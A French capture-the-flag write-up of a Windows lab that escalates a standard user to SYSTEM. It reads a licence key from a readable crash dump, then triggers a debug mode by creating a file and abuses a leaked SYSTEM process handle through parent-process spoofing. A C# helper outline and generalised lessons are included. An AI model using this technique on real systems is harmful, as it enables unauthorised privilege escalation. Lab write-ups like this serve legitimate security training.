# TBL-JUMP-01 — « Hand-Me-Down » (Windows, RE / privesc)

**User flag : `[REDACTED]`** (thème *crash dumps never forget*)
**Root flag : `[REDACTED]`** (thème *a door kept open for you*) — déposé dans `C:\Users\Public\root.txt`

Accès de départ : RDP, utilisateur **standard non-admin** `testuser`. Scénario : un prestataire externe a fait tourner son propre logiciel de supervision (**badr** + **Timberline Device Health Agent**) sur les jump boxes ; le contrat est terminé ; retrouver ce qu'il a laissé. Contrainte lab : **pas de reboot** (THM n'offre que Terminate, qui efface le disque), donc tout doit être solvable par `testuser` sans redémarrer.

---

## 0. Pilotage headless du RDP
`Xvfb :20` + `xfreerdp3 /drive:share,<loot>` + `xdotool` (XTEST). Boucle : écrire un script dans `\\tsclient\share\c.ps1`, le dot-sourcer dans la session PowerShell, récupérer la sortie via `\\tsclient\share\out.txt`. Le lecteur redirigé RDP sert de canal bidirectionnel attaquant ↔ cible.

## 1. User flag — le crash dump se souvient
Le dossier de config de l'agent est **ACL-denied** à `testuser` :
`C:\ProgramData\Timberline Systems\Device Health\config\agent.conf` → lecture ET écriture refusées.

Mais WER écrit des **crash dumps complets** dans un dossier **lisible** par `testuser` :
```
HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\LocalDumps\svchost.exe
  DumpType=2 (full)  DumpFolder=...\Device Health\crashdumps
```
Un dump existant (`svchost.exe.<pid>.dmp`, image mémoire du service SYSTEM qui a chargé `TimberlineHealthCore.dll`) contient la config en clair. Les chaînes UTF-16 révèlent :
```bash
strings -e l svchost.exe.<pid>.dmp | grep TDHA_
#   TDHA_LICENCE_KEY=THM{REDACTED}          <- user flag
#   TDHA_ASSET_TAG=AAAAAAAA...(80x 'A')     <- voir plus bas
```
Le dump était un artefact de build : quelqu'un avait mis un **asset tag de 80 'A'** → débordement de buffer sur la pile dans Core.dll → crash `0xc0000409` (STATUS_STACK_BUFFER_OVERRUN, attrapé par /GS → **DoS, pas RCE**). C'est ce crash de test qui a figé la licence (= user flag) dans un dump lisible. *Crash dumps never forget.*

## 2. Root — le vrai sujet : un handle SYSTEM laissé ouvert
### Le piège à éviter (où j'ai perdu du temps)
Le thème « crash dumps » explique **l'étape qu'on vient de faire (user flag)**, pas la suivante. Pistes explorées puis écartées, **toutes prouvées impasses** :
- la tâche SYSTEM `BadrClient` est en *AtStartup only* → injoignable sans reboot (leurre) ;
- rejouer/miner le dump pour un mot de passe admin → le dump ne contient QUE le user flag ;
- déclencher le débordement asset-tag → non atteignable par `testuser` (config/registre-env/tray tous fermés ; le tray n'est qu'un **stub d'affichage** avec `TBL-004821` codé en dur, il ne parle pas au service) ;
- `SERVICE_USER_DEFINED_CONTROL` → non concluant.

### Le vrai chemin
Le `C:\Temp\TDHA troubleshooting - draft.txt` dit : *« enable debug logging → the agent loads its support extension and relaunches the tray in support mode »*. La clé : **comment le debug s'active**.

**Le switch de debug = la simple EXISTENCE d'un fichier**, dans un dossier où les Users ont le droit d'ajouter un fichier :
```
icacls "...\Device Health\logs"   ->  BUILTIN\Users:(RX,WD)
```
```powershell
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force
```
~3 s plus tard, le service SYSTEM relance `TimberlineHealthTray.exe /debug` **dans la session de testuser**. (Le fichier reste à 0 octet et l'extension DLL ne se charge jamais — ce n'est PAS le vecteur ; le payoff est le process relancé.)

Ce tray `/debug`, qui **tourne sous testuser**, tient un handle **`PROCESS_ALL_ACCESS` (Full control) vers le svchost SYSTEM** (`TimberlineDHS`). Un process medium-integrity sous notre user qui détient un handle complet sur un process SYSTEM = **porte laissée ouverte**.

Le vol de token (`CreateProcessWithTokenW`) est fermé (le tray n'a ni `SeImpersonate` ni `SeAssignPrimaryToken`). Mais le **parent-process spoofing** n'exige que `PROCESS_CREATE_PROCESS` (inclus dans Full control) :

1. `OpenProcess(tray, PROCESS_DUP_HANDLE)` ;
2. `NtQuerySystemInformation(SystemExtendedHandleInformation=0x40)` → pour chaque handle du tray, `DuplicateHandle` puis `GetProcessId(dup)==svcPid` → on récupère le handle vers le svchost SYSTEM ;
3. `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &handleSvchost)` + `CreateProcess("cmd.exe")` → l'enfant **hérite du token primaire SYSTEM du parent**.

### Le gotcha décisif (3 essais perdus ici)
Un svchost de **service vit dans un job object**. L'enfant spoofé rejoint le job et est **tué au démarrage** : `CreateProcess` rend un PID mais le process meurt instantanément, 0 sortie, aucune erreur. Fix : ajouter **`CREATE_BREAKAWAY_FROM_JOB` (0x01000000)** aux `dwCreationFlags` (+ `CREATE_NO_WINDOW`). On utilise `cmd.exe` signé Microsoft → WDAC/WLDP passe. L'enfant naît en **session 0** : parfait pour de l'I/O fichier (lire le flag, copier vers `C:\Users\Public`), pas pour de l'UI.

```
whoami  ->  nt authority\system
type C:\Users\Administrator\Desktop\flag.txt      (le fichier s'appelle flag.txt, pas root.txt)
copy    C:\Users\Administrator\Desktop\flag.txt   C:\Users\Public\root.txt
```

*« A door kept open for you »* = le handle SYSTEM laissé ouvert dans le tray debug.

---

## Helper parent-spoof (C#, lancé en testuser)
```csharp
// flags = EXTENDED_STARTUPINFO_PRESENT | CREATE_BREAKAWAY_FROM_JOB | CREATE_NO_WINDOW
const uint FLAGS = 0x00080000 | 0x01000000 | 0x08000000;
// 1. OpenProcess(trayPid, PROCESS_DUP_HANDLE)
// 2. NtQuerySystemInformation(0x40) -> pour chaque entrée dont UniqueProcessId==trayPid :
//      DuplicateHandle(tray, h.Handle, self, out dup, 0, false, DUPLICATE_SAME_ACCESS)
//      if (GetProcessId(dup) == svcPid) found = dup;
// 3. InitializeProcThreadAttributeList(1) ;
//    UpdateProcThreadAttribute(list, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS=0x20000, &found) ;
//    CreateProcess(null, "cmd.exe /c C:\\Temp\\sys.bat", ..., FLAGS, ..., ref startupInfoEx, out pi)
```
Détection du bon tray : `Get-CimInstance Win32_Process -Filter "Name='TimberlineHealthTray.exe'" | ? CommandLine -match '/debug'`. Debug : spawn un enfant long (`ping -n 20`) + `Win32_Process GetOwner` pour confirmer `NT AUTHORITY\SYSTEM` et la survie (si mort instantané → il manque `CREATE_BREAKAWAY_FROM_JOB`).

## Chaîne en une ligne
`logs\TDHADEBUG.log` (switch par existence de fichier, `Users:RX,WD`) → service SYSTEM relance le tray `/debug` dans ma session avec un handle Full-control vers le svchost SYSTEM → `DuplicateHandle` + parent-spoof (pas besoin de SeImpersonate) → `CREATE_BREAKAWAY_FROM_JOB` pour survivre au job du service → **SYSTEM**.

## Leçons réutilisables
1. Le **nom/thème d'un flag explique l'étape franchie, pas forcément la suivante** — ne pas tunneliser.
2. Agent éditeur avec **helper en session user + service SYSTEM** = chercher un **mode debug/support déclenchable par l'utilisateur** (switch fichier, control code) qui relance le helper ou relâche la sécurité, puis **inspecter les handles du helper** (il tourne sous notre user) pour un **handle SYSTEM fuité**.
3. **Tester l'hypothèse pas chère d'abord** (créer le fichier switch) avant de conclure « c'est admin-gated ».
4. **Parent-spoof** = privesc sans SeImpersonate ; **svchost de service = job object** → `CREATE_BREAKAWAY_FROM_JOB` obligatoire, sinon l'enfant meurt silencieusement.
